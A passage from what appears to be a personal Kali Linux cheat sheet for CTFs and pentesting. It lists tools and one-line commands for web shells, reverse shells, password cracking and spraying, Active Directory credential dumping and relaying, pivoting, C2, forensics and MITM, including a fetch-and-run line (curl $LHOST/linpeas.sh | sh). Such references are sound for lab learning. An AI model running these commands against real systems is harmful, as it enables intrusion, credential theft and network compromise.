ls /usr/share/webshells/php /usr/share/laudanum
```

### weevely
Password-protected PHP shell and client.

```bash
weevely generate pass123 shell.php
weevely $URL/shell.php pass123
```

### webacoo, phpsploit
Web shells that hide in cookies and headers.

```bash
webacoo -g -o shell.php
```

### payloadsallthethings
Payload and bypass cheat sheets, offline.

```bash
ls /usr/share/payloadsallthethings
```

### arsenal-ng
Searchable command cheat sheets in the terminal.

```bash
arsenal-ng
```

### nishang, powersploit, powercat
PowerShell shells and tools to serve to Windows.

```bash
cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 .
ls /usr/share/windows-resources/powersploit
```

### hoaxshell, villain
Windows reverse shells over HTTP(S), with session handling.

```bash
hoaxshell -s $LHOST
villain
```

### unicorn-magic, sharpshooter, veil, shellter, hyperion
Payload wrappers and AV-evasion generators. Old signatures: Defender catches most default output.

```bash
unicorn-magic --help
veil --help
```

### donut, golang-github-binject-go-donut
Turns .NET/PE files into shellcode.

```bash
donut -i tool.exe -o tool.bin
```

### shellnoob, sickle-pdk
Shellcode writing and conversion.

```bash
shellnoob -h
sickle-pdk -h
```

### exe2hexbat
Turns an EXE into a script you can paste.

```bash
exe2hex -x nc.exe -p nc.ps1
```

### wixl
Builds MSI files on Linux (AlwaysInstallElevated)

```bash
wixl -o evil.msi evil.wxs
```

### isr-evilgrade
Fake software-update server.

```bash
evilgrade
```

### javasnoop
Hooks local Java applications.

```bash
javasnoop
```

### mingw-w64
Cross-compiles Windows exploits.

```bash
x86_64-w64-mingw32-gcc exploit.c -o exploit.exe -lws2_32
```

## 7. Passwords and hashes

Identify the hash, try rockyou, then rockyou with rules, then a targeted list. If rockyou plus best66 fails on a CTF hash, you probably have the wrong hash or the wrong path.

### username-anarchy
Turns real names into likely usernames.

```bash
username-anarchy -i names.txt
```

### keepassxc-full, kpcli
Open KeePass databases once you have the password.

```bash
keepassxc-cli ls -R vault.kdbx
kpcli --kdb vault.kdbx
```

### oathtool
Generates one-time codes from a stolen TOTP secret.

```bash
oathtool --totp -b SECRET
```

### hashcat
GPU cracker; run hashcat -I first to see which devices it can use.

```bash
hashcat -I
hashcat -m 1000 ntlm.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule
hashcat --identify hash.txt
hashcat -m 0 h.txt -a 3 '?u?l?l?l?l?d?d'
```

### john
CPU cracker, with more than 100 *2john extractors.

```bash
zip2john f.zip > h; john --wordlist=/usr/share/wordlists/rockyou.txt h
ssh2john id_rsa > h
keepass2john db.kdbx > h
john --show h
```

### johnny
GUI for John.

```bash
johnny
```

### hashid, hash-identifier, name-that-hash
Hash identification; -m prints the hashcat mode.

```bash
hashid -m '$HASH'
nth -t '$HASH'
```

### hashcat-utils
Helper binaries in /usr/lib/hashcat-utils.

```bash
/usr/lib/hashcat-utils/combinator.bin a.txt b.txt
```

### hydra, hydra-gtk
Online login brute force for many protocols.

```bash
hydra -l $U -P /usr/share/wordlists/rockyou.txt ssh://$IP -t 4
hydra -L users.txt -p $P $IP http-post-form "/login:u=^USER^&p=^PASS^:F=Invalid"
```

### medusa, ncrack, patator, legba, crowbar
Alternatives. legba is modern and fast; crowbar handles RDP and SSH keys.

```bash
medusa -h $IP -u $U -P pass.txt -M ssh
legba ssh -T $IP -U $U -P pass.txt
crowbar -b sshkey -s $IP/32 -u $U -k id_rsa
```

### brutespray
Brute forces services straight from nmap output.

```bash
brutespray -f all.gnmap
```

### thc-pptp-bruter, sucrack
PPTP VPN and local su brute force.

```bash
sucrack -h
```

### wordlists
Symlinks to every list; rockyou is already unpacked.

```bash
ls -lh /usr/share/wordlists/
```

### seclists
The main list collection.

```bash
ls /usr/share/seclists/Discovery/Web-Content
```

### cewl
Word list from a website.

```bash
cewl -d 2 -m 5 -w words.txt $URL
```

### crunch
Generates by pattern.

```bash
crunch 8 8 -t Pass%%%% -o list.txt
```

### bopscrk, scrappy
Targeted lists from personal facts or PDFs.

```bash
bopscrk -i
```

### rsmangler, wordlistraider, rling
Mutate, filter and de-duplicate lists.

```bash
rsmangler --file words.txt
```

### maskprocessor, statsprocessor, princeprocessor
Candidate generators to pipe into a cracker.

```bash
mp64 '?u?l?l?l?d?d'
```

### pack, pack2, pipal
Statistics on cracked passwords, to build masks.

```bash
pipal cracked.txt
```

### fcrackzip, rarcrack, pdfcrack
Archive and PDF crackers (john is usually faster)

```bash
fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt f.zip
pdfcrack -f f.pdf -w /usr/share/wordlists/rockyou.txt
```

### bruteforce-luks, bruteforce-salted-openssl, bruteforce-wallet
LUKS, openssl enc and wallet brute force.

```bash
bruteforce-salted-openssl -f words.txt -d sha256 -c aes-256-cbc file.enc
```

### truecrack
TrueCrypt volumes.

```bash
truecrack -t vol.tc -w words.txt
```

### ophcrack, ophcrack-cli, rainbowcrack, rcracki-mt
Rainbow tables, for LM and old NTLM.

```bash
ophcrack
```

### multiforcer, oclgausscrack, crack
Historic crackers.

```bash
multiforcer --help
```

### nasty, rephrase
Recover GPG passphrases you partly remember.

```bash
rephrase
```

### cisco7crack
Decodes Cisco type 7.

```bash
cisco7crack 0822455D0A16
```

### gpp-decrypt
Group Policy cpassword.

```bash
gpp-decrypt "CPASSWORD"
```

### chntpw
Resets local Windows passwords offline.

```bash
sudo chntpw -l SAM
```

### samdump2, creddump7
Hashes from offline SAM and SYSTEM hives.

```bash
samdump2 SYSTEM SAM
```

### cmospwd
BIOS passwords.

```bash
sudo cmospwd
```

### passdetective
Finds secrets in shell history.

```bash
PassDetective extract
```

## 8. Active Directory

Loop: get a credential → collect with BloodHound → find the edge → abuse it → repeat. Kerberos needs your clock within 5 minutes of the DC (`sudo ntpdate $DC`, or `faketime` for one command) and correct names in `/etc/hosts`.

### impacket-scripts, python3-impacket
**Core AD toolkit** for Kerberos, SMB, LDAP and MSSQL: Kerberoasting, AS-REP roasting, credential dumping, remote shells, relaying. Commands start with impacket-.

```bash
impacket-GetNPUsers $DOM/ -usersfile users.txt -no-pass -dc-ip $DC
impacket-GetUserSPNs $DOM/$U:$P -dc-ip $DC -request
impacket-secretsdump $DOM/$U:$P@$DC -just-dc
impacket-psexec $DOM/administrator@$IP -hashes :$NTHASH
impacket-getST -spn cifs/srv.$DOM -impersonate administrator $DOM/$U:$P
impacket-ntlmrelayx -tf targets.txt -smb2support
impacket-smbserver share . -smb2support
```

### kerbrute
User enumeration and spraying over Kerberos, without SMB logon events (~/go/bin)

```bash
kerbrute userenum -d $DOM --dc $DC users.txt
kerbrute passwordspray -d $DOM --dc $DC users.txt 'Winter2026!'
```

### bloodhound, neo4j
Attack-path graph (Community Edition). First run needs setup.

```bash
sudo bloodhound-setup
sudo bloodhound-start
```

### bloodhound-ce-python
Linux collector for BloodHound CE.

```bash
bloodhound-ce-python -d $DOM -u $U -p $P -ns $DC -c All --zip
```

### bloodhound.py
Collector for the **legacy** BloodHound only.

```bash
bloodhound-python -d $DOM -u $U -p $P -ns $DC -c All
```

### rusthound-ce
Fast CE collector in Rust (~/.cargo/bin); also collects ADCS.

```bash
rusthound-ce -d $DOM -u $U@$DOM -p $P -z
```

### sharphound
Windows collector to upload.

```bash
sharphound
```

### azurehound
Collector for Entra ID and Azure.

```bash
azurehound list -u $U -p $P -t $TENANT -o out.json
```

### bloodyad
Reads and abuses AD permissions over LDAP.

```bash
bloodyad --host $DC -d $DOM -u $U -p $P get writable
bloodyad --host $DC -d $DOM -u $U -p $P set password victim 'NewPass123!'
bloodyad --host $DC -d $DOM -u $U -p $P add groupMember "GROUP" $U
```

### certipy-ad
AD Certificate Services attacks (ESC1 and later)

```bash
certipy-ad find -u $U@$DOM -p $P -dc-ip $DC -vulnerable -stdout
certipy-ad req -u $U@$DOM -p $P -ca CA-NAME -template TEMPLATE -upn administrator@$DOM
certipy-ad auth -pfx administrator.pfx -dc-ip $DC
```

### certi
Older ADCS client.

```bash
certi -h
```

### ldeep
Deep LDAP enumeration.

```bash
ldeep ldap -u $U -p $P -d $DOM -s ldap://$DC all dump/
```

### python3-ldapdomaindump
LDAP dump as HTML and JSON.

```bash
ldapdomaindump -u "$DOM\\$U" -p $P $DC -o ldd/
```

### evil-winrm, evil-winrm-py
WinRM shell with upload and download.

```bash
evil-winrm -i $IP -u $U -p $P
evil-winrm -i $IP -u $U -H $NTHASH
```

### responder
Captures NetNTLM hashes through LLMNR and NBT-NS.

```bash
sudo responder -I tun0
```

### mitm6
IPv6 DNS takeover; pair with ntlmrelayx.

```bash
sudo mitm6 -d $DOM -i eth0
```

### coercer
Forces a server to authenticate to you.

```bash
coercer scan -t $IP -u $U -p $P -d $DOM
coercer coerce -l $LHOST -t $IP -u $U -p $P -d $DOM
```

### krbrelayx
Unconstrained delegation abuse; includes dnstool, addspn, printerbug.

```bash
dnstool -u "$DOM\\$U" -p $P -r attacker -a add -d $LHOST $DC
```

### kerberoast
Original kerberoast scripts; impacket replaces them.

```bash
kerberoast -h
```

### rubeus
Kerberos abuse from Windows (upload it)

```bash
ls /usr/share/windows-resources/rubeus
.\Rubeus.exe kerberoast /nowrap   # on target
```

### mimikatz
Windows credential extraction (upload it)

```bash
ls /usr/share/windows-resources/mimikatz/x64
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit   # on target
```

### faketime, ntpsec-ntpdate
Fix Kerberos clock skew.

```bash
sudo ntpdate $DC
faketime -f "+7h" klist
```

### donpapi
Collects DPAPI secrets, browser passwords and saved credentials from many hosts.

```bash
donpapi collect -t $IP -u $U -p $P -d $DOM
```

### pre2k
Finds computer accounts that still use their default password.

```bash
pre2k unauth -d $DOM -dc-ip $DC -inputfile computers.txt
```

### petitpotam-dfscoerce
Force a server to authenticate to you, one method each.

```bash
PetitPotam.py -u $U -p $P -d $DOM $LHOST $DC
dfscoerce.py -u $U -p $P -d $DOM $LHOST $DC
```

### targetedkerberoast
Kerberoasts users you can write to.

```bash
targetedKerberoast.py -v -d $DOM -u $U -p $P --dc-ip $DC
```

### gmsadumper
Reads gMSA password hashes you have rights to.

```bash
gMSADumper.py -u $U -p $P -d $DOM
```

### windapsearch
Quick LDAP queries for users, groups and computers.

```bash
windapsearch -d $DOM --dc-ip $DC -u $U@$DOM -p $P -U
```

### lapsdumper
Reads LAPS passwords.

```bash
lapsdumper -u $U -p $P -d $DOM
```

### python3-dploot, hekatomb
DPAPI: browser, vault and credential secrets.

```bash
dploot credentials -d $DOM -u $U -p $P -t $IP
```

### redsnarf, spraykatz
Remote credential dumping (older)

```bash
redsnarf -h
```

### passing-the-hash
pth-* tools that accept hashes.

```bash
pth-smbclient -U "$DOM/$U%aad3b435b51404eeaad3b435b51404ee:$NTHASH" //$IP/C$
```

### wmi-client
WMI queries.

```bash
wmic -U "$DOM/$U%$P" //$IP "SELECT Name FROM Win32_Process"
```

### wce
Old Windows Credentials Editor.

```bash
wce
```

### spray, sprayhound, sprayingtoolkit
Password spraying; sprayhound respects lockout.

```bash
sprayhound -d $DOM -dc $DC -U users.txt -p 'Winter2026!'
```

### gss-ntlmssp
NTLM plug-in for GSSAPI, used by PowerShell remoting.

```bash
dpkg -L gss-ntlmssp
```

### powershell
PowerShell on Linux.

```bash
pwsh
```

## 9. Privilege escalation

Check by hand first, since it is quicker than reading linPEAS output: `id`, `sudo -l`, SUID files, capabilities, cron, listening ports; on Windows `whoami /all`. Then automate.

### peass
linPEAS and winPEAS.

```bash
cp /usr/share/peass/linpeas/linpeas.sh . && python3 -m http.server 80
curl http://$LHOST/linpeas.sh | sh   # on target
.\winPEASx64.exe   # on target
```

### pspy
Watches processes without root; finds cron jobs.

```bash
pspy-binaries
./pspy64 -pf -i 1000   # on target
```

### linux-exploit-suggester
Kernel exploit candidates. The plain command only opens the readme, so call the script.

```bash
/usr/share/linux-exploit-suggester/linux-exploit-suggester.sh --uname "$(uname -a)"
```

### lynis
Thorough local hardening audit.

```bash
sudo lynis audit system
```

### unix-privesc-check
Older shell audit script.

```bash
unix-privesc-check standard
```

### windows-privesc-check
Older Windows audit binary.

```bash
windows-privesc-check
```

### tiger
Local Unix security audit.

```bash
sudo tiger
```

### windows-binaries, ncat-w32
nc.exe, plink.exe, wget.exe and more to upload.

```bash
ls /usr/share/windows-resources/binaries
```

## 10. Pivoting, tunnels and file transfer

If the target has a second network card or a service on 127.0.0.1, you need a tunnel. Default to **ligolo-ng** (a real route, so nmap works) or **chisel** (single port or SOCKS).

### ptunnel-ng, torsocks
ICMP tunnel, and Tor for a single command.

```bash
sudo ptunnel-ng -p $IP -l 2222 -r 127.0.0.1 -R 22
```

### putty-tools
Converts PuTTY keys to OpenSSH.

```bash
puttygen key.ppk -O private-openssh -o id_rsa
```

### ligolo-ng
TUN-based pivot, no proxychains needed.

```bash
sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601
./agent -connect $LHOST:11601 -ignore-cert   # on target
sudo ip route add 172.16.1.0/24 dev ligolo   # then: session, start
```

### ligolo-ng-common-binaries, chisel-common-binaries
Prebuilt agents for other systems.

```bash
ligolo-ng-common-binaries
chisel-common-binaries
```

### ligolo-mp
Multiplayer ligolo.

```bash
ligolo-mp -h
```

### chisel
TCP tunnel over HTTP.

```bash
chisel server -p 8000 --reverse
./chisel client $LHOST:8000 R:socks   # on target
./chisel client $LHOST:8000 R:8080:127.0.0.1:8080   # on target
```

### proxychains4
Sends TCP tools through SOCKS; use nmap -sT -Pn.

```bash
proxychains4 -q nmap -sT -Pn -p 445 172.16.1.5
```

### sshuttle
VPN over SSH.

```bash
sshuttle -r $U@$IP 172.16.1.0/24
```

### openssh-client
Built-in forwards.

```bash
ssh -L 8080:127.0.0.1:80 $U@$IP
ssh -D 1080 -N $U@$IP
ssh -R 4444:127.0.0.1:4444 $U@$IP
```

### redsocks
Transparent redirect into a SOCKS proxy.

```bash
redsocks -h
```

### gsocket
Connects two hosts behind NAT through a relay (third-party server)

```bash
gs-netcat -h
```

### iodine, dns2tcp, dnscat2, dnscat2-client, dnscat2-server
Tunnels over DNS.

```bash
sudo iodined -f -c -P pass 10.0.0.1 t.example.com
dnscat --help
```

### ptunnel
TCP over ICMP.

```bash
sudo ptunnel -h
```

### proxytunnel, stunnel, stunnel4, sslh, udptunnel, pwnat, tundeep
Other tunnels: CONNECT proxy, TLS wrap, port sharing, UDP, NAT, layer 2.

```bash
proxytunnel -h
```

### secure-socket-funneling-windows-binaries
SSF tunnelling binaries for Windows.

```bash
ls /usr/share/windows-resources/secure-socket-funneling
```

### miredo
IPv6 (Teredo) through NAT.

```bash
miredo -h
```

### cntlm
Local proxy that signs in to an NTLM proxy.

```bash
cntlm -h
```

### goshs, raven, python3-wsgidav
File servers with **upload** support.

```bash
goshs -p 80
raven --help
wsgidav --host 0.0.0.0 --port 80 --root . --auth anonymous
```

### atftpd, tftpd32
TFTP servers.

```bash
sudo atftpd --daemon --port 69 /srv/tftp
```

### wgetpaste
Uploads text to a public pastebin; never use it for loot.

```bash
wgetpaste -h
```

### axel
Parallel downloader.

```bash
axel -n 8 https://example.com/file.iso
```

## 11. Command and control

Only for authorised engagements and labs. For most CTF boxes a plain shell is enough; learn one framework properly (Sliver is a good choice).

### sliver
Modern Go C2 with mTLS, HTTP and DNS.

```bash
sliver-server
generate --mtls $LHOST --os windows --save .   # in the console
```

### havoc
C2 with a GUI and the Demon agent.

```bash
havoc server --profile profile.yaotl
havoc client
```

### powershell-empire, starkiller
PowerShell and Python agents; Starkiller is the web UI.

```bash
sudo powershell-empire server
```

### adaptixc2
Extensible C2 with a GUI.

```bash
adaptixserver -h
```

### merlin-server, merlin-agent
HTTP/2 and HTTP/3 C2.

```bash
merlinserver
```

### poshc2
Proxy-aware C2.

```bash
posh-project -h
```

### silenttrinity, koadic, ibombshell
Older Windows post-exploitation frameworks.

```bash
koadic
```

### godoh
DNS-over-HTTPS C2 proof of concept.

```bash
godoh --help
```

### cymothoa, hotpatch
Inject code into running Linux processes.

```bash
cymothoa -S
```

### caldera
MITRE's automated adversary emulation.

```bash
caldera
```

### python3-atomic-operator
Runs Atomic Red Team tests.

```bash
atomic-operator --help
```

### kali-autopilot
Builds scripted attack chains.

```bash
kali-autopilot
```

## 12. Reverse engineering

Go from cheap to expensive: `file` → `strings` → **diec** (packer?) → decompiler → debugger. Rename variables as you understand them; that is most of the work.

### file-strings
First look at any binary (file, binutils)

```bash
file ./chall; strings -n 8 ./chall | less
objdump -d -M intel ./chall | less
readelf -a ./chall | less
```

### detect-it-easy
Detects compiler, packer and protector.

```bash
diec ./chall
```

### ghidra
Full decompiler suite, free.

```bash
ghidra
```

### ida-free
IDA Free 9.4, installed in /opt; not on your PATH.

```bash
/opt/ida-free-9.4/ida ./chall
```

### ghidra-mcp
Bridge that lets an AI client query Ghidra (~/.local/bin)

```bash
ghidra-mcp --help
```

### rizin-cutter, rz-ghidra
Rizin GUI with the Ghidra decompiler built in.

```bash
cutter ./chall
```

### rizin
CLI reversing framework, fork of radare2.

```bash
rizin -A ./chall
afl; pdf @ main; pdg @ main   # inside; pdg needs rz-ghidra
```

### radare2
The original; rabin2, rax2 and radiff2 are handy alone.

```bash
r2 -A ./chall
rabin2 -I ./chall
rax2 0x41424344
```

### gdb
The debugger.

```bash
gdb -q ./chall
b *main; run; x/20gx $rsp; info registers   # inside
```

### pwndbg
GDB build with exploit-focused views.

```bash
pwndbg ./chall
```

### gdb-multiarch, libc6-armhf-cross
Debugs ARM, MIPS and other architectures.

```bash
gdb-multiarch -q ./chall
```

### angr-z3-frida
Symbolic execution, constraint solving and runtime hooking.

```bash
angr-python solve.py
python3 -c "from z3 import *"
frida-trace -i strcmp ./chall
```

### gef, gdb-peda
GDB extensions; gef is the better maintained.

```bash
gef ./chall
```

### edb-debugger
GUI debugger for Linux, like OllyDbg.

```bash
edb --run ./chall
```

### ollydbg
32-bit Windows debugger, runs under wine.

```bash
ollydbg
```

### ltrace-strace
Library and system calls; ltrace often shows the strcmp.

```bash
ltrace ./chall
strace -f ./chall
```

### upx-ucl
Unpacks UPX.

```bash
upx-ucl -d packed -o unpacked
```

### jadx
**Android first choice**: APK to Java.

```bash
jadx -d out app.apk
jadx-gui app.apk
```

### apktool
APK to smali and back, for patching.

```bash
apktool d app.apk -o app
apktool b app -o new.apk
```

### dex2jar, jd-gui, bytecode-viewer
DEX to JAR; Java decompiler GUIs.

```bash
d2j-dex2jar app.apk
jd-gui app-dex2jar.jar
```

### libsmali-java
smali assembler and disassembler.

```bash
baksmali d classes.dex -o out
```

### quark-engine
Scores Android malware behaviour.

```bash
quark -a app.apk -s
```

### android-sdk, google-nexus-tools
Android platform tools; adb and fastboot.

```bash
nexus-adb devices
```

### pyinstxtractor
Unpacks PyInstaller executables.

```bash
pyinstxtractor chall.exe
```

### python3-pyinstaller, pyinstaller
Packs Python into one executable.

```bash
pyi-archive_viewer chall
```

### readpe, ruby-pedump
PE headers, sections and resources.

```bash
readpe file.exe
pesec file.exe
```

### dotnet-rcedit
.NET 8 SDK, and rcedit for editing EXE resources.

```bash
dotnet --info
rcedit --help
```

### capstone-tool, python3-capstone, python3-distorm3
Disassemble raw bytes.

```bash
cstool x64 "4889e5"
```

### nasm, clang
Assembler and compiler.

```bash
nasm -f elf64 s.asm -o s.o
```

### imhex, hexwalk, ncurses-hexedit, shed, xxd
Hex editors. ImHex has a pattern language.

```bash
imhex
xxd file | head
```

### bpf-linker, bpftool
eBPF linker, and bpftool to inspect loaded programs.

```bash
sudo bpftool prog list
bpf-linker --help
```

## 13. Binary exploitation and fuzzing

Start with **checksec**; its output tells you which technique is possible. Then find the offset, leak an address, and build the chain with pwntools.

### pwntools
Exploit scripting library; also gives the pwn and checksec commands.

```bash
pwn checksec ./chall
pwn template ./chall --host $IP --port 1337 > x.py
pwn cyclic 200
pwn cyclic -l 0x6161616c
```

### one_gadget-seccomp-tools
One-shot libc gadgets and seccomp filters.

```bash
one_gadget libc.so.6
seccomp-tools dump ./chall
```

### ropper, ropgadget
ROP gadget search.

```bash
ropper --file ./chall --search "pop rdi"
ROPgadget --binary ./chall --ropchain
```

### msf-pattern
Offset finding and small assemblers from Metasploit.

```bash
msf-pattern_create -l 300
msf-pattern_offset -l 300 -q 0x41336341
msf-nasm_shell
```

### qemu-user, qemu-system-x86
Runs ARM or MIPS binaries, or a kernel challenge.

```bash
qemu-arm -L /usr/arm-linux-gnueabihf ./chall
qemu-arm -g 1234 ./chall
```

### afl++
Coverage-guided fuzzing.

```bash
afl-cc -o t t.c && afl-fuzz -i in -o out -- ./t
```

### spike, sfuzz, bed, doona
Network protocol fuzzers.

```bash
generic_send_tcp $IP 9999 trun.spk 0 0
doona -m HTTP -t $IP
```

### offsec-awae-python2, python2
Python 2 for old exploits.

```bash
python2 old_exploit.py
```

## 14. Crypto and steganography

For stego, work in this order: `file`, `exiftool`, `strings`, `binwalk`, then format-specific tools. Then **stegseek** for JPEG and **zsteg** for PNG.

### python3-ciphey
Guesses and decodes layered encodings.

```bash
ciphey -t "aGVsbG8="
```

### stegseek
Cracks steghide passwords in seconds.

```bash
stegseek image.jpg /usr/share/wordlists/rockyou.txt
```

### zsteg
LSB data in PNG and BMP.

```bash
zsteg -a image.png
```

### sagemath, python3-sage, python3-gmpy2
Number theory, lattices and elliptic curves.

```bash
sage solve.sage
```

### rsactftool
Tries many attacks on a weak RSA key.

```bash
RsaCtfTool --publickey key.pem --private
```

### openssl
Keys, certificates and ciphers.

```bash
openssl rsa -pubin -in pub.pem -text -noout
openssl enc -d -aes-256-cbc -pbkdf2 -in f.enc -k pass
```

### ccrypt
Simple file encryption (.cpt)

```bash
ccdecrypt file.cpt
```

### aeskeyfind, rsakeyfind, aesfix
Recover keys from memory images.

```bash
aeskeyfind mem.raw
rsakeyfind mem.raw
```

### libimage-exiftool-perl
**Metadata, always run it**.

```bash
exiftool image.jpg
```

### exiv2, exifprobe, metacam
Other metadata readers.

```bash
exiv2 -pa image.jpg
```

### steghide
Data in JPEG, BMP, WAV and AU.

```bash
steghide info image.jpg
steghide extract -sf image.jpg -p ""
```

### stegcracker
Brute forces steghide passwords (slow)

```bash
stegcracker image.jpg /usr/share/wordlists/rockyou.txt
```

### stegosuite, stegsnow, snowdrop
Image GUI, whitespace stego and text watermarks.

```bash
stegsnow -C file.txt
```

### cryptsetup, cryptsetup-bin, cryptsetup-initramfs, cryptsetup-nuke-password
LUKS volumes; the nuke add-on destroys keys on purpose.

```bash
sudo cryptsetup luksOpen disk.img x
```

### gtkhash
Checksum GUI.

```bash
gtkhash
```

## 15. Forensics and incident response

Work on a **copy** and record its hash. Disk: mmls → fls → icat. Network: Wireshark. Windows logs: chainsaw. Memory: Volatility 3 (`vol`).

### sleuthkit
File-system forensics from the CLI.

```bash
mmls disk.img
fls -r -o 2048 disk.img
icat -o 2048 disk.img 1234 > out.bin
```

### volatility3
Memory image analysis.

```bash
vol -f mem.raw windows.info
vol -f mem.raw windows.pslist
vol -f mem.raw windows.hashdump
```

### libemail-outlook-message-perl, mpack, msitools
Open Outlook messages, email attachments and MSI installers.

```bash
msgconvert mail.msg
munpack mail.eml
msiextract setup.msi
```

### autopsy
Browser UI for Sleuth Kit.

```bash
sudo autopsy
```

### binwalk, binwalk3
Finds and extracts embedded files.

```bash
binwalk -e firmware.bin
```

### unblob, sasquatch
More accurate extractor; sasquatch handles odd vendor SquashFS.

```bash
unblob firmware.bin
```

### foremost, scalpel, magicrescue, recoverjpeg
File carving.

```bash
foremost -i disk.img -o out/
```

### bulk-extractor
Pulls emails, URLs and keys from any image.

```bash
bulk_extractor -o out/ disk.img
```

### testdisk, photorec, gpart
Partition repair, and photorec for files.

```bash
sudo testdisk disk.img
```

### extundelete, ext4magic, ext3grep, scrounge-ntfs, undbx
Undelete for ext, NTFS and Outlook Express.

```bash
extundelete disk.img --restore-all
```

### ddrescue, safecopy, myrescue, recoverdm
Copy failing disks.

```bash
dd_rescue /dev/sdX disk.img
```

### dc3dd, dcfldd, guymager
Imaging with hashes.

```bash
sudo dc3dd if=/dev/sdX of=disk.img hash=sha256 log=img.log
```

### ewf-tools, afflib-tools, xmount
E01 and AFF image formats.

```bash
sudo ewfmount img.E01 /mnt/ewf
```

### dislocker
Opens BitLocker volumes.

```bash
sudo dislocker -V disk.img -uPASSWORD -- /mnt/bl
```

### fatcat, zerofree, gdisk, gparted, parted, cgpt
File-system and partition tools.

```bash
fatcat disk.img -i
```

### plaso, python3-plaso
Super timelines. Kali prefixes the commands with plaso-. **Currently crashes at startup on this machine**, see the broken tools list.

```bash
plaso-log2timeline --storage-file t.plaso disk.img
plaso-psort -o l2tcsv -w timeline.csv t.plaso
```

### chainsaw, sigma-cli
Hunts Windows event logs with Sigma rules.

```bash
chainsaw search "mimikatz" evtx/
sigma-cli --help
```

### grokevt
Older .evt log reader.

```bash
grokevt-parselog -h
```

### regripper, reglookup, libhivex-bin, winregfs
Registry hives offline.

```bash
regripper -r NTUSER.DAT -a
hivexsh SYSTEM
```

### pst-utils
Outlook PST.

```bash
readpst -o out/ mail.pst
```

### oletools
**Office macros**.

```bash
olevba doc.docm
oleid doc.doc
rtfobj file.rtf
```

### pdfid, pdf-parser
Suspicious PDF analysis.

```bash
pdfid file.pdf
pdf-parser -s /JavaScript file.pdf
```

### dumpzilla, galleta, pasco
Browser artefacts: Firefox and old IE.

```bash
dumpzilla ~/.mozilla/firefox/PROFILE
```

### rifiuti, rifiuti2, vinetto
Recycle Bin and Thumbs.db.

```bash
rifiuti-vista '$Recycle.Bin/'
```

### missidentify, forensics-colorize, forensic-artifacts, mac-robber, python3-dfdatetime, python3-dfvfs, python3-dfwinreg
Supporting tools and libraries.

```bash
missidentify -r ./files
```

### dwarf2json
Builds Linux symbol files for Volatility 3.

```bash
dwarf2json linux --elf vmlinux > sym.json
```

### memdump
Dumps physical memory (modern kernels restrict this)

```bash
sudo memdump > mem.raw
```

### hashdeep, ssdeep, hashrat
Recursive and fuzzy hashing.

```bash
hashdeep -r dir/ > hashes.txt
ssdeep -b file
```

### yara
Pattern matching for malware.

```bash
yara -r rules.yar ./samples
```

### clamav
Antivirus scan.

```bash
clamscan -r ./samples
```

### chkrootkit, rkhunter, unhide, unhide.rb
Rootkit and hidden-process checks.

```bash
sudo chkrootkit
sudo rkhunter --check --sk
```

### 7zip, unar, unrar, cabextract
Archives; 7z also opens ISO, MSI and VHD.

```bash
7z x file.7z
unar file.rar
```

### etl-tools
Windows ETL traces to pcap or XML (~/.local/bin)

```bash
etl2pcap -h
etl2xml -h
```

### malware-lab
Your own lab script in ~/malware-lab.

```bash
ls ~/malware-lab
```

## 16. Traffic capture and MITM

Reading captures is a core CTF skill. MITM tools disrupt real networks, so use them only on a segment you are allowed to test.

### wireshark, tshark, wireshark-common
Main analyser. Try Statistics → Protocol Hierarchy first.

```bash
wireshark cap.pcapng
tshark -r cap.pcapng -Y http.request -T fields -e http.host -e http.request.uri
```

### tcpdump
Capture from the CLI.

```bash
sudo tcpdump -i tun0 -w cap.pcap
sudo tcpdump -i tun0 icmp   # proves blind RCE
```

### tcpflow, tcpick, chaosreader, bruteshark, xplico
Rebuild sessions and files from a capture.

```bash
tcpflow -r cap.pcap -o flows/
brutesharkcli --help
```

### ngrep
grep for packets.

```bash
sudo ngrep -d eth0 -W byline "password" port 80
```

### netsniff-ng, tcpreplay, hexinject, t50, netwag
Capture, replay and build packets.

```bash
sudo tcpreplay -i eth0 cap.pcap
```

### python3-scapy
Python packet library and shell.

```bash
sudo scapy
```

### bettercap, bettercap-ui
Modern MITM for LAN, Wi-Fi and BLE.

```bash
sudo bettercap -iface eth0
net.probe on; net.show   # inside
```

### ettercap-graphical
Classic MITM GUI.

```bash
sudo ettercap -G
```

### dsniff
arpspoof, dnsspoof and password sniffing.

```bash
sudo arpspoof -i eth0 -t $IP $GW
```

### inetsim
Fakes common internet services for malware analysis.

```bash
sudo inetsim
```

### dnschef
Fake DNS proxy, good for malware and mobile.

```bash
sudo dnschef --fakeip $LHOST --interface 0.0.0.0
```

### sslsplit, sslstrip, sslsniff
TLS interception (HSTS defeats sslstrip)

```bash
sslsplit -h
```

### above
Passive finder of weak network protocols.

```bash
sudo above --interface eth0 --timer 120
```

### yersinia
Layer 2: STP, DTP, CDP, DHCP.

```bash
sudo yersinia -G
```

### macchanger, multimac
Changes your MAC.

```bash
sudo macchanger -r eth0
```

### evil-ssdp
Fake UPnP devices to collect credentials.

```bash
evil-ssdp eth0
```

### netsed, ferret-sidejack, hamster-sidejack, driftnet, fiked, sniffjoke
Older interception tools.

```bash
sudo driftnet -i eth0
```

### arpwatch, darkstat, snort
Monitoring and intrusion detection.

```bash
snort --version
```

### portspoof, sentrypeer
Defensive decoys.

```bash
portspoof -h
```

### vlan, voiphopper
VLAN interfaces and VLAN hopping.

```bash
sudo voiphopper -h
```

### ethtool, ifenslave, iw, rfkill
Interface configuration.

```bash
sudo ethtool eth0
rfkill list
```

## 17. Wi-Fi

Needs an adapter with monitor mode and injection. Flow: monitor → capture a handshake or PMKID → crack with hashcat mode 22000. Test only networks you own or are hired to test.

### aircrack-ng
The standard suite.

```bash
sudo airmon-ng check kill; sudo airmon-ng start wlan0
sudo airodump-ng wlan0mon
sudo airodump-ng -c 6 --bssid $BSSID -w cap wlan0mon
aircrack-ng -w /usr/share/wordlists/rockyou.txt cap-01.cap
```

### hcxtools, hcxdumptool
Capture PMKIDs, then convert for hashcat.

```bash
sudo hcxdumptool -i wlan0 -w cap.pcapng
hcxpcapngtool -o h.22000 cap.pcapng
hashcat -m 22000 h.22000 /usr/share/wordlists/rockyou.txt
```

### wifite
Automates the usual attacks.

```bash
sudo wifite
```

